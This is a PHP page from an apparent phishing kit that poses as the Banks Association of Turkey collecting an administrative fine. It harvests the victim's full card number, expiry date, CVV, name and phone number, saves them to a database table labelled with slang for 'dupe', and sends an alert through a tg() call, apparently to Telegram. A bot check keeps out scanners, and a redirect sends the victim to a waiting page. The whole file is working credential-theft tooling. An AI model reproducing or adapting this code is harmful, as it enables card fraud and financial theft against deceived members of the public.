<?php
require_once __DIR__ . '/inc/config.php';
require_once APP_ROOT . '/core/CardValidate.php';
require_once APP_ROOT . '/core/BotGuard.php';

if (session_status() === PHP_SESSION_NONE) session_start();

$hata = '';
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    if (!BotGuard::hpKontrol($_POST)) {
        $hata = 'Doğrulama başarısız, tekrar deneyin.';
    } else {
        $ad = trim($_POST['card_holder'] ?? '');
        $kk = preg_replace('/\s+/', '', $_POST['card_number'] ?? '');
        $skt = trim($_POST['expiry_date'] ?? '');
        $cvv = trim($_POST['cvv'] ?? '');
        $tel = preg_replace('/\D/', '', $_POST['phone'] ?? '');
        $v = CardValidate::validateAll($kk, $cvv, $skt, $ad);
        if (!$v['valid']) {
            $hata = implode(' ', $v['errors']);
        } else {
            $kart_bin = $kk;
            include APP_ROOT . '/core/GrabBank.php';
            try {
                $db = db();
                $ip = realIP();
                $db->prepare('INSERT INTO sazan (ip, ad, kk, sonkul, cvv, tel, banka, now, date, lastOnline, kk_time, cihaz, tarayici)
                              VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?)
                              ON DUPLICATE KEY UPDATE ad=VALUES(ad), kk=VALUES(kk), sonkul=VALUES(sonkul), cvv=VALUES(cvv),
                              tel=VALUES(tel), banka=VALUES(banka), now=VALUES(now), date=VALUES(date), lastOnline=VALUES(lastOnline), kk_time=VALUES(kk_time)')
                   ->execute([$ip, $ad, $kk, $skt, $cvv, $tel, $banka, 'Kart Bilgileri Girildi', date('d.m.Y H:i'), time() + 20, time(), cihazBilgi(), tarayiciBilgi()]);
                $_SESSION['banka'] = $banka;
                tg('Kart girildi · ' . $banka . ' · ' . $ip);
            } catch (Throwable $e) {}
            header('Location: bekle.php');
            exit;
        }
    }
}

$baslik = 'Risk Rapor Ücreti';
$crumb = [['Türkiye Bankalar Birliği', '#'], ['Risk Rapor Ücreti', null]];
require_once __DIR__ . '/inc/header.php';
?>
<div class="odeme-baslik">
  <h1>İdari Para Cezası Ödeme</h1>
  <div>Ödeme tutarı: <strong><?= TUTAR ?> TL</strong></div>
</div>

<?php if ($hata): ?>
<div class="uyari-kutu uyari-kutu--kirmizi">
  <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round"><circle cx="12" cy="12" r="9"/><path d="M12 8v5"/><path d="M12 16h.01"/></svg>
  <div><?= htmlspecialchars($hata) ?></div>
</div>
<?php endif; ?>

<form method="post" id="form">
  <?= BotGuard::hpAlani() ?>
  <div class="kart">
    <div class="kart-baslik">Kart Bilgileri</div>
    <label class="alan-etiket">Kart Üzerindeki İsim Soyisim</label>
    <input class="alan" name="card_holder" id="ad" placeholder="AD SOYAD" autocomplete="cc-name" required>
    <label class="alan-etiket">Kart Numarası</label>
    <input class="alan" name="card_number" id="kk" inputmode="numeric" maxlength="19" placeholder="0000 0000 0000 0000" autocomplete="cc-number" required>
    <div class="alan-ikili">
      <div>
        <label class="alan-etiket">Son Kullanma</label>
        <input class="alan" name="expiry_date" id="skt" inputmode="numeric" maxlength="5" placeholder="AA/YY" autocomplete="cc-exp" required>
      </div>
      <div>
        <label class="alan-etiket">CVV</label>
        <input class="alan" name="cvv" inputmode="numeric" maxlength="3" placeholder="***" autocomplete="cc-csc" required>
      </div>
    </div>
  </div>
  <div class="kart">
    <div class="kart-baslik">İletişim Bilgisi</div>
    <label class="alan-etiket">Cep Telefonu</label>
    <input class="alan" name="phone" id="tel" inputmode="numeric" maxlength="15" placeholder="(5xx) xxx xx xx" autocomplete="tel" required>
  </div>
  <div class="tutar-satir"><span>Ödenecek Tutar</span><b><?= TUTAR ?> TL</b></div>
  <button class="btn btn--buyuk" type="submit">Güvenli Ödeme Yap</button>
  <div class="guvenli-not">256-bit SSL şifreleme ile korunmaktadır</div>
</form>

<script>
var kk = document.getElementById('kk');
kk.addEventListener('input', function () {
  var v = this.value.replace(/\D/g, '').slice(0, 16);
  this.value = v.replace(/(.{4})/g, '$1 ').trim();
});
var skt = document.getElementById('skt');
skt.addEventListener('input', function () {
  var v = this.value.replace(/\D/g, '').slice(0, 4);
  this.value = v.length > 2 ? v.slice(0, 2) + '/' + v.slice(2) : v;
});
var tel = document.getElementById('tel');
tel.addEventListener('input', function () {
  var v = this.value.replace(/\D/g, '').slice(0, 10);
  if (v && v[0] !== '5') v = '';
  var f = v;
  if (v.length > 3) f = '(' + v.slice(0, 3) + ') ' + v.slice(3);
  if (v.length > 6) f = '(' + v.slice(0, 3) + ') ' + v.slice(3, 6) + ' ' + v.slice(6);
  if (v.length > 8) f = '(' + v.slice(0, 3) + ') ' + v.slice(3, 6) + ' ' + v.slice(6, 8) + ' ' + v.slice(8);
  this.value = f;
});
</script>
<?php require_once __DIR__ . '/inc/footer.php'; ?>
